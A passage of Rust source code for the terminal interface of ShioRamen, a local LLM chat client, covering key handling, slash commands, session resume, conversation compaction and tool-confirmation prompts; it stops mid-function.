// SPDX-License-Identifier: GPL-3.0-or-later
use std::cell::{Cell, RefCell};
use std::collections::HashMap;
use std::io;
use std::path::PathBuf;

use anyhow::Result;
use crossterm::{
    event::{
        DisableBracketedPaste, DisableMouseCapture, EnableBracketedPaste, EnableMouseCapture,
        Event, EventStream, KeyCode, KeyEvent, KeyModifiers, MouseEventKind,
    },
    execute,
    terminal::{EnterAlternateScreen, LeaveAlternateScreen, disable_raw_mode, enable_raw_mode},
};
use futures_util::StreamExt;
use ratatui::{Terminal, backend::CrosstermBackend, text::Line};
use tokio::sync::{mpsc, oneshot};

use crate::chat::ChatSession;
use crate::client::{AgentTurn, LlamaClient, Message, SamplingParams, ToolDef};
use crate::config::SkillDef;
use crate::context;
use crate::tools::ToolExecutor;

mod completion;
mod confirm;
mod context_budget;
mod input;
mod palette;
mod paste;
mod recording;
mod render;
mod skill;
mod stream;
mod supersede;
mod tool_call;
mod tool_result;
use completion::do_complete;
use confirm::{fmt_confirm_prompt, needs_confirm};
use context_budget::{context_used_pct, msg_size, trim_to_budget, trim_to_budget_before};
use input::{char_end_at, char_start_before, cursor_line_col, line_starts, next_word, prev_word};
use paste::{handle_paste, paste_clipboard};
use recording::{Recorder, default_recording_path};
use render::render;
use skill::expand_skill_prompt;
use stream::{consume_raw_buf, finalize_streaming, replace_latex};
#[cfg(test)]
use supersede::{SUPERSEDE_STUB_SENTINEL, is_supersede_stub};
use supersede::{
    stub_oldest_tool_results_in_turn, supersede_prior_tool_for_key, supersede_spec_for,
};
use tool_call::fmt_call;
use tool_result::{cap_tool_result, result_needs_chunk_nudge};

// ── Events from model task → TUI ─────────────────────────────────────────────

enum TuiEvent {
    /// A streaming token (non-agent mode).
    StreamToken(String),
    /// A tool call is starting; the string is a short display label.
    ToolStart(String),
    /// A tool call finished; the string is a one-line result preview.
    ToolDone(String),
    /// The model needs confirmation before a destructive action.
    NeedsConfirm {
        prompt: String,
        reply_tx: oneshot::Sender<bool>,
    },
    /// Non-streaming text response (agent mode final answer).
    AssistantText(String),
    /// The turn completed successfully; contains the updated message history.
    TurnDone(Vec<Message>),
    /// The turn failed.
    TurnError(String),
    /// Plan mode was toggled by the model.
    PlanModeChanged(bool),
    /// Auto-compact finished; carries the summary text (Ok) or error (Err).
    AutoCompactDone(Result<String, String>),
    /// A background command (e.g. /stats, /model) finished and produced text
    /// to display.  `Ok` is rendered as an info entry, `Err` as an error.
    BackgroundInfo(Result<String, String>),
    /// `/include` finished walking the filesystem.  On success the handler
    /// pushes the file blocks into `app.messages` and emits a summary.
    IncludeResult(Result<IncludeOutcome, String>),
}

/// Result of a successful `/include` walk, prepared off the main loop so the
/// handler only has to push it onto the conversation.
struct IncludeOutcome {
    path_str: String,
    content: String,
    count: usize,
    total_bytes: usize,
}

// ── Chat display ──────────────────────────────────────────────────────────────

struct ChatEntry {
    kind: EntryKind,
    text: String,
    /// Rendered lines and the width they were laid out for (see `render.rs`).
    rendered: RefCell<Option<(usize, Vec<Line<'static>>)>>,
}

impl ChatEntry {
    fn new(kind: EntryKind, text: &str) -> Self {
        Self {
            kind,
            text: text.to_string(),
            rendered: RefCell::new(None),
        }
    }
}

#[derive(Clone, Copy, Debug)]
enum EntryKind {
    User,
    Assistant,
    Thinking,
    ToolCall,
    ToolResult,
    Info,
    Error,
}

struct InputState {
    input: String,
    cursor: usize,
    history: Vec<String>,
    hist_idx: Option<usize>,
    saved: String, // input saved when browsing history
    comp_candidates: Vec<String>,
    comp_idx: usize,
}

impl InputState {
    fn new() -> Self {
        Self {
            input: String::new(),
            cursor: 0,
            history: Vec::new(),
            hist_idx: None,
            saved: String::new(),
            comp_candidates: Vec::new(),
            comp_idx: 0,
        }
    }
}

struct StreamState {
    streaming: Option<String>,
    thinking: Option<String>,
    in_think: bool,
    raw_buf: String,
    show_thinking: bool,
}

impl StreamState {
    fn new(show_thinking: bool) -> Self {
        Self {
            streaming: None,
            thinking: None,
            in_think: false,
            raw_buf: String::new(),
            show_thinking,
        }
    }
}

// ── App state ─────────────────────────────────────────────────────────────────

struct App {
    // Chat session state
    messages: Vec<Message>,
    tools: Vec<ToolDef>,
    executor: Option<ToolExecutor>,
    client: LlamaClient,
    sampling: SamplingParams,

    // Display
    entries: Vec<ChatEntry>,
    stream: StreamState,
    /// First visible line while `auto_scroll` is off.
    scroll: u32,
    /// Follow new output.  Off while the user has scrolled up.
    auto_scroll: bool,
    /// Largest useful `scroll` value, as of the last frame drawn.
    max_scroll: Cell<u32>,

    // Input
    editor: InputState,

    /// Base64 data-URLs of images attached via Ctrl+V, sent with the next message.
    attached_images: Vec<String>,

    // Tab completion state
    // Async communication from model task
    event_tx: mpsc::UnboundedSender<TuiEvent>,
    event_rx: mpsc::UnboundedReceiver<TuiEvent>,

    /// Custom skills loaded from shio.toml, keyed by name.
    skills: HashMap<String, SkillDef>,

    status: AppStatus,
    anim_frame: u8,    // cycles 0-2 while Waiting, drives the thinking animation
    select_mode: bool, // when true, mouse capture is disabled so the terminal can select text
    plan_mode: bool,   // true when the model has entered plan/read-only mode
    quit: bool,

    // Handle to the background task behind `Waiting` (model turn, /compact or
    // /include); aborted on Esc and on quit.
    model_task: Option<tokio::task::JoinHandle<()>>,

    /// Context window size in tokens (0 = unknown).  Used to trim history
    /// before dispatch so we never send more than ~80 % of the context.
    ctx_size: u32,

    /// Active conversation recorder (`/record` … `/stop-record`).  When `Some`,
    /// every entry pushed into the chat log is mirrored to the file.  Dropped
    /// on exit, which flushes and closes the file.
    recording: Option<Recorder>,
}

enum AppStatus {
    Idle,
    Waiting,
    Confirming {
        prompt: String,
        reply_tx: oneshot::Sender<bool>,
    },
    ConfirmExit,
}

impl App {
    fn new(session: ChatSession) -> Self {
        let (event_tx, event_rx) = mpsc::unbounded_channel::<TuiEvent>();
        Self {
            messages: session.messages,
            tools: session.tools,
            executor: session.executor,
            client: session.client,
            sampling: session.sampling,
            entries: Vec::new(),
            stream: StreamState::new(session.show_thinking),
            scroll: 0,
            auto_scroll: true,
            max_scroll: Cell::new(0),
            editor: InputState::new(),
            attached_images: Vec::new(),
            event_tx,
            event_rx,
            skills: session.skills,
            status: AppStatus::Idle,
            anim_frame: 0,
            select_mode: false,
            plan_mode: false,
            quit: false,
            model_task: None,
            ctx_size: session.ctx_size,
            recording: None,
        }
    }

    fn push_entry(&mut self, kind: EntryKind, text: &str) {
        if let Some(rec) = self.recording.as_mut() {
            rec.write_entry(kind, text);
        }
        self.entries.push(ChatEntry::new(kind, text));
    }
    fn push_info(&mut self, text: &str) {
        self.push_entry(EntryKind::Info, text);
    }
}

// ── Entry point ───────────────────────────────────────────────────────────────

pub async fn run(session: ChatSession) -> Result<()> {
    let mut terminal = TerminalGuard::enter()?;
    let result = run_loop(&mut terminal.term, session).await;

    // Explicit finish keeps the error path visible while Drop remains a fallback.
    terminal.finish()?;
    result
}

struct TerminalGuard {
    term: Terminal<CrosstermBackend<io::Stdout>>,
    restored: bool,
}

impl TerminalGuard {
    fn enter() -> Result<Self> {
        enable_raw_mode()?;
        let mut out = io::stdout();
        execute!(
            out,
            EnterAlternateScreen,
            EnableMouseCapture,
            EnableBracketedPaste
        )?;
        let backend = CrosstermBackend::new(out);
        let term = Terminal::new(backend)?;
        Ok(Self {
            term,
            restored: false,
        })
    }

    fn finish(mut self) -> Result<()> {
        self.restore()?;
        self.restored = true;
        Ok(())
    }

    fn restore(&mut self) -> Result<()> {
        disable_raw_mode()?;
        execute!(
            self.term.backend_mut(),
            LeaveAlternateScreen,
            DisableMouseCapture,
            DisableBracketedPaste
        )?;
        self.term.show_cursor()?;
        Ok(())
    }
}

impl Drop for TerminalGuard {
    fn drop(&mut self) {
        if !self.restored {
            let _ = disable_raw_mode();
            let _ = execute!(
                self.term.backend_mut(),
                LeaveAlternateScreen,
                DisableMouseCapture,
                DisableBracketedPaste
            );
            let _ = self.term.show_cursor();
        }
    }
}

async fn run_loop(
    term: &mut Terminal<CrosstermBackend<io::Stdout>>,
    session: ChatSession,
) -> Result<()> {
    let has_tools = session.executor.is_some();
    let has_skills = !session.skills.is_empty();
    let mut app = App::new(session);

    let welcome = match (has_tools, has_skills) {
        (true, true) => {
            "ShioRamen ready — tool use ON.  /new /resume /clear /compact /stats /include <path> /tools /skills /record /stop-record /exit   PgUp/Dn to scroll"
        }
        (true, false) => {
            "ShioRamen ready — tool use ON.  /new /resume /clear /compact /stats /include <path> /tools /record /stop-record /exit   PgUp/Dn to scroll"
        }
        (false, true) => {
            "ShioRamen ready.  /new /resume /clear /compact /stats /include <path> /skills /record /stop-record /exit   PgUp/Dn to scroll"
        }
        (false, false) => {
            "ShioRamen ready.  /new /resume /clear /compact /stats /include <path> /record /stop-record /exit   PgUp/Dn to scroll"
        }
    };
    app.push_info(welcome);

    let mut events = EventStream::new();
    let mut ticker = tokio::time::interval(std::time::Duration::from_millis(400));
    ticker.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Delay);
    term.draw(|f| render(f, &app))?;

    while !app.quit {
        tokio::select! {
            maybe_ev = events.next() => match maybe_ev {
                Some(Ok(Event::Key(key))) => {
                    app.quit = handle_key(&mut app, key).await;
                }
                Some(Ok(Event::Mouse(mouse))) => {
                    match mouse.kind {
                        MouseEventKind::ScrollUp   => view_scroll(&mut app, -3),
                        MouseEventKind::ScrollDown => view_scroll(&mut app,  3),
                        _ => {}
                    }
                }
                Some(Ok(Event::Paste(text))) => {
                    handle_paste(&mut app, text);
                }
                Some(Ok(Event::Resize(_, _))) => {}   // just re-render
                Some(Err(e)) => return Err(e.into()),
                None => { app.quit = true; }
                _ => {}
            },
            maybe_model = app.event_rx.recv() => {
                if let Some(ev) = maybe_model {
                    handle_model_event(&mut app, ev);
                }
            },
            _ = ticker.tick() => {
                if matches!(app.status, AppStatus::Waiting) {
                    app.anim_frame = app.anim_frame.wrapping_add(1);
                }
            }
        }

        term.draw(|f| render(f, &app))?;
    }

    if let Some(h) = app.model_task.take() {
        h.abort();
    }

    // Auto-save session to disk (best-effort — don't fail the exit).
    if app.messages.len() > 1
        && let Ok(path) = crate::session::latest_path()
        && let Err(e) = crate::session::save(&app.messages, &path)
    {
        eprintln!("⚠️  Could not save session: {e}");
    }

    Ok(())
}

// ── Key handling ──────────────────────────────────────────────────────────────

/// Returns `true` if the application should quit.
async fn handle_key(app: &mut App, key: KeyEvent) -> bool {
    use KeyCode::*;
    use KeyModifiers as Mods;

    // In ConfirmExit state: y/Enter quits, anything else cancels.
    if matches!(app.status, AppStatus::ConfirmExit) {
        match key.code {
            Char('y') | Char('Y') | Enter => return true,
            _ => {
                app.status = AppStatus::Idle;
            }
        }
        return false;
    }

    // In Confirming state: only y/n/Escape accepted.
    if let AppStatus::Confirming { .. } = &app.status {
        match key.code {
            Char('y') | Char('Y') => send_confirm(app, true),
            Char('n') | Char('N') | Esc | Enter => send_confirm(app, false),
            // The full request may only be readable in the chat log.
            PageUp => view_scroll(app, -10),
            PageDown => view_scroll(app, 10),
            _ => {}
        }
        return false;
    }

    // While waiting for model: Esc aborts the turn; Ctrl+C quits.
    if matches!(app.status, AppStatus::Waiting) {
        match key.code {
            Esc => {
                interrupt(app);
            }
            PageUp => view_scroll(app, -10),
            PageDown => view_scroll(app, 10),
            Char('c') if key.modifiers.contains(Mods::CONTROL) => return true,
            _ => {}
        }
        return false;
    }

    // ── Normal editing ────────────────────────────────────────────────────────
    match (key.code, key.modifiers) {
        // Ctrl+C / Ctrl+D → ask for confirmation before quitting.
        (Char('c'), m) | (Char('d'), m) if m.contains(Mods::CONTROL) => {
            app.status = AppStatus::ConfirmExit;
        }

        // Newline: Alt+Enter, Shift+Enter, or Ctrl+J inserts a literal newline.
        (Enter, m) if m.contains(Mods::ALT) || m.contains(Mods::SHIFT) => {
            app.editor.input.insert(app.editor.cursor, '\n');
            app.editor.cursor += 1;
            app.editor.comp_candidates.clear();
        }
        (Char('j'), m) if m.contains(Mods::CONTROL) => {
            app.editor.input.insert(app.editor.cursor, '\n');
            app.editor.cursor += 1;
            app.editor.comp_candidates.clear();
        }
        // Submit — but if the line ends with `\`, replace it with a newline instead.
        (Enter, _) => {
            if app.editor.cursor > 0
                && app.editor.input.as_bytes().get(app.editor.cursor - 1) == Some(&b'\\')
            {
                app.editor
                    .input
                    .replace_range(app.editor.cursor - 1..app.editor.cursor, "\n");
                // cursor stays at same byte offset (replacing 1 byte with 1 byte)
                app.editor.comp_candidates.clear();
            } else {
                submit(app).await;
            }
        }

        // Delete
        (Backspace, _) if app.editor.cursor > 0 => {
            let new = char_start_before(&app.editor.input, app.editor.cursor);
            app.editor.input.drain(new..app.editor.cursor);
            app.editor.cursor = new;
            app.editor.comp_candidates.clear();
        }
        (Delete, _) if app.editor.cursor < app.editor.input.len() => {
            let next = char_end_at(&app.editor.input, app.editor.cursor);
            app.editor.input.drain(app.editor.cursor..next);
            app.editor.comp_candidates.clear();
        }

        // Cursor movement
        (Left, m) if m.contains(Mods::CONTROL) => {
            app.editor.cursor = prev_word(&app.editor.input, app.editor.cursor);
        }
        (Right, m) if m.contains(Mods::CONTROL) => {
            app.editor.cursor = next_word(&app.editor.input, app.editor.cursor);
        }
        (Left, _) => {
            app.editor.cursor = char_start_before(&app.editor.input, app.editor.cursor);
        }
        (Right, _) => {
            app.editor.cursor = char_end_at(&app.editor.input, app.editor.cursor);
        }
        (Home, _) => {
            let (line, _) = cursor_line_col(&app.editor.input, app.editor.cursor);
            app.editor.cursor = line_starts(&app.editor.input)[line];
        }
        (End, _) => {
            let (line, _) = cursor_line_col(&app.editor.input, app.editor.cursor);
            let starts = line_starts(&app.editor.input);
            app.editor.cursor = if line + 1 < starts.len() {
                starts[line + 1] - 1 // position of the '\n', not past it
            } else {
                app.editor.input.len()
            };
        }

        // Up: move cursor up one line within multi-line input, or go to history.
        (Up, _) => {
            let (line, col) = cursor_line_col(&app.editor.input, app.editor.cursor);
            if line == 0 {
                hist_prev(app);
            } else {
                let starts = line_starts(&app.editor.input);
                let prev_start = starts[line - 1];
                let prev_len = starts[line] - 1 - prev_start; // bytes before the '\n'
                app.editor.cursor = prev_start + col.min(prev_len);
            }
        }
        // Down: move cursor down one line within multi-line input, or go to history.
        (Down, _) => {
            let (line, col) = cursor_line_col(&app.editor.input, app.editor.cursor);
            let starts = line_starts(&app.editor.input);
            if line + 1 >= starts.len() {
                hist_next(app);
            } else {
                let next_start = starts[line + 1];
                let next_len = if line + 2 < starts.len() {
                    starts[line + 2] - 1 - next_start
                } else {
                    app.editor.input.len() - next_start
                };
                app.editor.cursor = next_start + col.min(next_len);
            }
        }

        // Scroll
        (PageUp, _) => view_scroll(app, -10),
        (PageDown, _) => view_scroll(app, 10),

        // Tab completion
        (Tab, _) => do_complete(app),

        // Select mode toggle
        (F(2), _) => toggle_select_mode(app),

        // Bash-style line editing
        (Char('a'), m) if m.contains(Mods::CONTROL) => {
            let (line, _) = cursor_line_col(&app.editor.input, app.editor.cursor);
            app.editor.cursor = line_starts(&app.editor.input)[line];
        }
        (Char('e'), m) if m.contains(Mods::CONTROL) => {
            let (line, _) = cursor_line_col(&app.editor.input, app.editor.cursor);
            let starts = line_starts(&app.editor.input);
            app.editor.cursor = if line + 1 < starts.len() {
                starts[line + 1] - 1
            } else {
                app.editor.input.len()
            };
        }
        (Char('u'), m) if m.contains(Mods::CONTROL) => {
            app.editor.input.clear();
            app.editor.cursor = 0;
            app.editor.comp_candidates.clear();
        }
        (Char('w'), m) if m.contains(Mods::CONTROL) => {
            let new_cursor = prev_word(&app.editor.input, app.editor.cursor);
            app.editor.input.drain(new_cursor..app.editor.cursor);
            app.editor.cursor = new_cursor;
            app.editor.comp_candidates.clear();
        }

        // Paste from clipboard (Ctrl+V): attach image or insert text.
        (Char('v'), m) if m.contains(Mods::CONTROL) => {
            paste_clipboard(app);
        }

        // Regular character
        (Char(c), _) => {
            app.editor.input.insert(app.editor.cursor, c);
            app.editor.cursor += c.len_utf8();
            app.editor.comp_candidates.clear();
        }

        _ => {}
    }

    false
}

fn toggle_select_mode(app: &mut App) {
    use std::io::stdout;
    let want_select = !app.select_mode;
    let result = if want_select {
        execute!(stdout(), DisableMouseCapture)
    } else {
        execute!(stdout(), EnableMouseCapture)
    };
    match result {
        Ok(()) => app.select_mode = want_select,
        Err(e) => app.push_entry(
            EntryKind::Error,
            &format!("Failed to toggle select mode: {e}"),
        ),
    }
}

fn send_confirm(app: &mut App, yes: bool) {
    let old = std::mem::replace(&mut app.status, AppStatus::Waiting);
    if let AppStatus::Confirming { reply_tx, .. } = old {
        let _ = reply_tx.send(yes);
    }
}

/// Abort the background task and discard anything it already sent.
fn interrupt(app: &mut App) {
    if let Some(h) = app.model_task.take() {
        h.abort();
    }
    // Events may already be queued (or about to be: abort is asynchronous).
    // With a fresh channel a late result cannot overwrite the conversation.
    (app.event_tx, app.event_rx) = mpsc::unbounded_channel();
    finalize_streaming(app);
    app.status = AppStatus::Idle;
    app.plan_mode = false;
    app.push_info("Interrupted.");
}

fn view_scroll(app: &mut App, delta: i32) {
    let max = app.max_scroll.get();
    let from = if app.auto_scroll {
        max
    } else {
        app.scroll.min(max)
    };
    app.scroll = from.saturating_add_signed(delta).min(max);
    // Reaching the bottom resumes following new output.
    app.auto_scroll = app.scroll == max;
}

fn hist_prev(app: &mut App) {
    if app.editor.history.is_empty() {
        return;
    }
    match app.editor.hist_idx {
        None => {
            app.editor.saved = app.editor.input.clone();
            app.editor.hist_idx = Some(app.editor.history.len() - 1);
        }
        Some(0) => return,
        Some(ref mut i) => {
            *i -= 1;
        }
    }
    let idx = app.editor.hist_idx.expect("hist_idx set in match above");
    app.editor.input = app.editor.history[idx].clone();
    app.editor.cursor = app.editor.input.len();
}

fn hist_next(app: &mut App) {
    match app.editor.hist_idx {
        None => (),
        Some(idx) if idx + 1 >= app.editor.history.len() => {
            app.editor.hist_idx = None;
            app.editor.input = app.editor.saved.clone();
            app.editor.cursor = app.editor.input.len();
        }
        Some(ref mut i) => {
            *i += 1;
            let idx = *i;
            app.editor.input = app.editor.history[idx].clone();
            app.editor.cursor = app.editor.input.len();
        }
    }
}

// ── Input submission ──────────────────────────────────────────────────────────

async fn submit(app: &mut App) {
    let input = app.editor.input.trim().to_string();
    if input.is_empty() && app.attached_images.is_empty() {
        return;
    }

    // Save to input history (deduplicate consecutive identical entries).
    if app.editor.history.last() != Some(&input) {
        app.editor.history.push(input.clone());
    }
    app.editor.hist_idx = None;
    app.editor.input.clear();
    app.editor.cursor = 0;
    app.editor.comp_candidates.clear();
    app.auto_scroll = true;

    match input.as_str() {
        "/exit" | "/quit" => {
            app.status = AppStatus::ConfirmExit;
            return;
        }
        "/reset" | "/clear" => {
            app.messages.truncate(1);
            app.entries.clear();
            app.stream.streaming = None;
            app.push_info("History cleared.");
            return;
        }
        "/new" => {
            app.messages.truncate(1);
            app.entries.clear();
            app.stream.streaming = None;
            if let Ok(path) = crate::session::latest_path()
                && path.exists()
            {
                let _ = std::fs::remove_file(&path);
            }
            app.push_info("New session — history and saved session cleared.");
            return;
        }
        "/resume" => {
            cmd_resume(app);
            return;
        }
        "/compact" => {
            cmd_compact(app);
            return;
        }
        "/model" => {
            cmd_model(app);
            return;
        }
        "/stats" => {
            cmd_stats(app);
            return;
        }
        "/tools" => {
            if app.tools.is_empty() {
                app.push_info("No tools available.");
            } else {
                let list = app
                    .tools
                    .iter()
                    .map(|t| format!("{} — {}", t.function.name, t.function.description))
                    .collect::<Vec<_>>()
                    .join("\n");
                app.push_info(&list);
            }
            return;
        }
        "/skills" => {
            if app.skills.is_empty() {
                app.push_info(
                    "No custom skills defined. Add [skills.<name>] sections to shio.toml.",
                );
            } else {
                let mut names: Vec<&String> = app.skills.keys().collect();
                names.sort();
                let list = names
                    .iter()
                    .map(|name| format!("/{} — {}", name, app.skills[*name].description))
                    .collect::<Vec<_>>()
                    .join("\n");
                app.push_info(&list);
            }
            return;
        }
        _ if input.starts_with("/include ") => {
            let path_str = input["/include ".len()..].trim();
            cmd_include(app, path_str);
            return;
        }
        "/record" => {
            cmd_record(app, None);
            return;
        }
        _ if input.starts_with("/record ") => {
            let path_str = input["/record ".len()..].trim();
            let custom = if path_str.is_empty() {
                None
            } else {
                Some(path_str.to_string())
            };
            cmd_record(app, custom);
            return;
        }
        "/stop-record" => {
            cmd_stop_record(app);
            return;
        }
        _ => {}
    }

    // Custom skill dispatch (built-in commands take precedence above).
    if let Some(expanded) = try_expand_skill(app, &input) {
        app.push_entry(EntryKind::User, &input);
        app.messages.push(Message::user(&expanded));
        app.status = AppStatus::Waiting;
        app.anim_frame = 0;
        dispatch_turn(app);
        return;
    }

    // Regular user message (with optional images).
    app.push_entry(EntryKind::User, &input);
    if app.attached_images.is_empty() {
        app.messages.push(Message::user(&input));
    } else {
        let images = std::mem::take(&mut app.attached_images);
        app.messages.push(Message::user_with_images(input, images));
    }
    app.status = AppStatus::Waiting;
    app.anim_frame = 0;
    dispatch_turn(app);
}

fn cmd_record(app: &mut App, custom_path: Option<String>) {
    if let Some(rec) = app.recording.as_ref() {
        let p = rec.path.display().to_string();
        app.push_info(&format!(
            "Already recording to {p}. Use /stop-record to stop."
        ));
        return;
    }
    let path = match custom_path {
        Some(s) => PathBuf::from(s),
        None => match default_recording_path() {
            Ok(p) => p,
            Err(e) => {
                app.push_entry(EntryKind::Error, &format!("record: {e}"));
                return;
            }
        },
    };
    match Recorder::open(path) {
        Ok(rec) => {
            let p = rec.path.display().to_string();
            app.recording = Some(rec);
            app.push_info(&format!(
                "Recording started → {p}. Use /stop-record to stop; leaving chat also stops it."
            ));
        }
        Err(e) => app.push_entry(EntryKind::Error, &format!("record: {e:#}")),
    }
}

fn cmd_stop_record(app: &mut App) {
    match app.recording.take() {
        Some(rec) => {
            let p = rec.path.display().to_string();
            // BufWriter is dropped here; trailing buffered bytes flush on drop.
            drop(rec);
            app.push_info(&format!("Recording stopped → {p}"));
        }
        None => app.push_info("Not currently recording."),
    }
}

fn cmd_include(app: &mut App, path_str: &str) {
    // /include mutates app.messages, so it must serialize against any other
    // task that might also touch the conversation (model turn, /compact).
    if !matches!(app.status, AppStatus::Idle) {
        app.push_info("Busy — wait for the current task to finish, then retry /include.");
        return;
    }

    app.push_info(&format!("Including {path_str}…"));
    app.status = AppStatus::Waiting;
    app.anim_frame = 0;

    let path_str = path_str.to_string();
    let path_buf = std::path::PathBuf::from(&path_str);
    let tx = app.event_tx.clone();
    app.model_task = Some(tokio::spawn(async move {
        // The walk + read happens on a blocking thread, but the surrounding
        // task is independent of the main event loop, so the TUI keeps drawing.
        let walk = tokio::task::spawn_blocking(move || context::collect(&path_buf)).await;
        let ev = match walk {
            Err(e) => TuiEvent::IncludeResult(Err(format!("include: {e}"))),
            Ok(Err(e)) => TuiEvent::IncludeResult(Err(format!("include: {e}"))),
            Ok(Ok(files)) => {
                let count = files.len();
                let total_bytes: usize = files.iter().map(|(_, c)| c.len()).sum();
                let content = context::format_as_blocks(&files);
                TuiEvent::IncludeResult(Ok(IncludeOutcome {
                    path_str,
                    content,
                    count,
                    total_bytes,
                }))
            }
        };
        let _ = tx.send(ev);
    }));
}

fn cmd_stats(app: &mut App) {
    let client = app.client.clone();
    let tx = app.event_tx.clone();
    tokio::spawn(async move {
        let ev = match client.slots().await {
            Ok(slots) => {
                let lines: Vec<String> = slots
                    .iter()
                    .map(|s| {
                        let state = if s.is_processing { "busy" } else { "idle" };
                        let pct = (s.n_past * 100).checked_div(s.n_ctx).unwrap_or(0);
                        format!(
                            "slot {}: {state}  {}/{} tokens used ({}%)",
                            s.id, s.n_past, s.n_ctx, pct
                        )
                    })
                    .collect();
                TuiEvent::BackgroundInfo(Ok(lines.join("\n")))
            }
            Err(e) => TuiEvent::BackgroundInfo(Err(format!("stats: {e}"))),
        };
        let _ = tx.send(ev);
    });
}

fn cmd_resume(app: &mut App) {
    // Resume rewrites app.messages and app.entries; refuse if a model task or
    // earlier compact is still in flight.
    if !matches!(app.status, AppStatus::Idle) {
        app.push_info("Busy — wait for the current task to finish, then retry /resume.");
        return;
    }

    // File IO is local and tiny (a few KB JSON), so it stays on the main task
    // — no observable freeze and no need for the spawn/event dance.
    let path = match crate::session::find_latest() {
        Ok(Some(p)) => p,
        Ok(None) => {
            app.push_info("No saved session for this project.");
            return;
        }
        Err(e) => {
            app.push_entry(EntryKind::Error, &format!("resume: {e}"));
            return;
        }
    };
    let saved = match crate::session::load(&path) {
        Ok(m) => m,
        Err(e) => {
            app.push_entry(EntryKind::Error, &format!("resume: {e}"));
            return;
        }
    };

    // Discard the saved system prompt — keep the live one so config changes
    // (prompt style, AGENTS.md, etc.) take effect when resuming.
    let history: Vec<Message> = saved.into_iter().skip(1).collect();
    let count = history.len();

    // Replace history: live system prompt + every saved non-system message.
    let sys = app.messages[0].clone();
    app.messages.clear();
    app.messages.push(sys);

    // Replay user/assistant turns as visible display entries so the user can
    // see what they are resuming.  Tool calls and tool results are kept in
    // app.messages (so the model still has full context) but skipped here to
    // keep the recap concise.
    app.entries.clear();
    app.stream.streaming = None;
    app.stream.thinking = None;
    app.stream.in_think = false;
    for m in &history {
        match m.role.as_str() {
            "user" => {
                if let Some(text) = m.text_content() {
                    app.push_entry(EntryKind::User, text);
                }
            }
            "assistant" => {
                if let Some(text) = m.text_content()
                    && !text.is_empty()
                {
                    app.push_entry(EntryKind::Assistant, &replace_latex(text.to_string()));
                }
            }
            _ => {}
        }
    }
    app.messages.extend(history);
    app.push_info(&format!(
        "Resumed {count} message(s) from {}",
        path.display()
    ));
    app.auto_scroll = true;
}

fn cmd_compact(app: &mut App) {
    // Need at least one non-system message to summarize.
    if app.messages.len() <= 1 {
        app.push_info("Nothing to compact — conversation is empty.");
        return;
    }

    // Refuse to start a compact while another async task (model turn or
    // earlier compact) is still in flight — otherwise we would race with it
    // and stack two AutoCompactDone events on the queue.
    if !matches!(app.status, AppStatus::Idle) {
        app.push_info("Busy — wait for the current task to finish, then retry /compact.");
        return;
    }

    app.push_info("Compacting conversation…");
    start_compact(app);
}

/// Summarize the conversation off the main loop so the TUI stays responsive;
/// the result arrives as `TuiEvent::AutoCompactDone`.
fn start_compact(app: &mut App) {
    app.status = AppStatus::Waiting;
    app.anim_frame = 0;
    let client = app.client.clone();
    let mut msgs = app.messages.clone();
    let sampling = app.sampling;
    let tx = app.event_tx.clone();
    app.model_task = Some(tokio::spawn(async move {
        msgs.push(Message::user(
            "Summarize our conversation so far in a concise but thorough way. \
             Preserve key decisions, file paths, code changes, and any pending \
             tasks. This summary will replace the conversation history to free \
             up context.",
        ));
        let result = client.chat_collect(&msgs, sampling).await;
        let _ = tx.send(TuiEvent::AutoCompactDone(result.map_err(|e| e.to_string())));
    }));
}

fn cmd_model(app: &mut App) {
    // Snapshot the inputs we need for the context-usage line so the background
    // task does not borrow `app`.  The percentage reflects state at the moment
    // the command was issued, which is what the user expects.
    let client = app.client.clone();
    let tx = app.event_tx.clone();
    let ctx_size = app.ctx_size;
    let ctx_pct = context_used_pct(&app.messages, &app.tools, app.ctx_size);
    tokio::spawn(async move {
        let ev = match client.props().await {
            Ok(props) => {
                let gs = &props.default_generation_settings;
                let model_name = if gs.model.is_empty() {
                    "(unknown)".to_string()
                } else {
                    gs.model.clone()
                };
                let ctx_line = if let Some(pct) = ctx_pct {
                    format!("{ctx_size} tokens ({pct}% used)")
                } else if ctx_size > 0 {
                    format!("{ctx_size} tokens")
                } else {
                    format!("{} tokens", gs.n_ctx)
                };
                let lines = [
                    format!("Model:          {model_name}"),
                    format!("Context:        {ctx_line}"),
                    format!("Slots:          {}", props.total_slots),
                    format!("Temperature:    {:.2}", gs.temperature),
                    format!("Top-p:          {:.2}", gs.top_p),
                    format!("Repeat penalty: {:.2}", gs.repeat_penalty),
                ];
                TuiEvent::BackgroundInfo(Ok(lines.join("\n")))
            }
            Err(e) => TuiEvent::BackgroundInfo(Err(format!("model: {e}"))),
        };
        let _ = tx.send(ev);
    });
}

/// If `input` is a skill invocation (`/<name> [args]`), return the expanded
/// prompt. Returns `None` for unknown skill names or non-slash input.
/// Built-in commands are checked by the caller before this is reached.
fn try_expand_skill(app: &App, input: &str) -> Option<String> {
    let rest = input.strip_prefix('/')?;
    let (skill_name, raw_args) = match rest.find(char::is_whitespace) {
        Some(pos) => (&rest[..pos], rest[pos + 1..].trim()),
        None => (rest, ""),
    };
    let skill = app.skills.get(skill_name)?;
    Some(expand_skill_prompt(&skill.prompt, raw_args))
}

fn dispatch_turn(app: &mut App) {
    // Safety-net trim: drop old messages only when very close to the context
    // ceiling (95%).  The normal path is auto-compact at 80% after TurnDone,
    // so this should rarely fire.
    if app.ctx_size > 0 {
        let tools_overhead = serde_json::to_string(&app.tools).map_or(0, |s| s.len());
        let budget = (app.ctx_size as usize * 4 * 95 / 100).saturating_sub(tools_overhead);
        let dropped = trim_to_budget(&mut app.messages, budget);
        if dropped > 0 {
            app.push_info(&format!(
                "Context limit critical — dropped {dropped} old message(s) from history."
            ));
        }
    }

    let client = app.client.clone();
    let msgs = app.messages.clone();
    let sampling = app.sampling;
    let tools = app.tools.clone();
    let executor = app.executor.clone();
    let tx = app.event_tx.clone();

    let ctx_size = app.ctx_size;
    app.model_task = Some(tokio::spawn(async move {
        run_model_task(client, msgs, sampling, tools, executor, tx, ctx_size).await;
    }));
}

// ── Model event handling ──────────────────────────────────────────────────────

fn handle_model_event(app: &mut App, ev: TuiEvent) {
    match ev {
        TuiEvent::StreamToken(token) => {
            app.stream.raw_buf.push_str(&token);
            consume_raw_buf(
                &mut app.stream.raw_buf,
                &mut app.stream.in_think,
                &mut app.stream.streaming,
                &mut app.stream.thinking,
            );
        }
        TuiEvent::ToolStart(label) => {
            finalize_streaming(app);
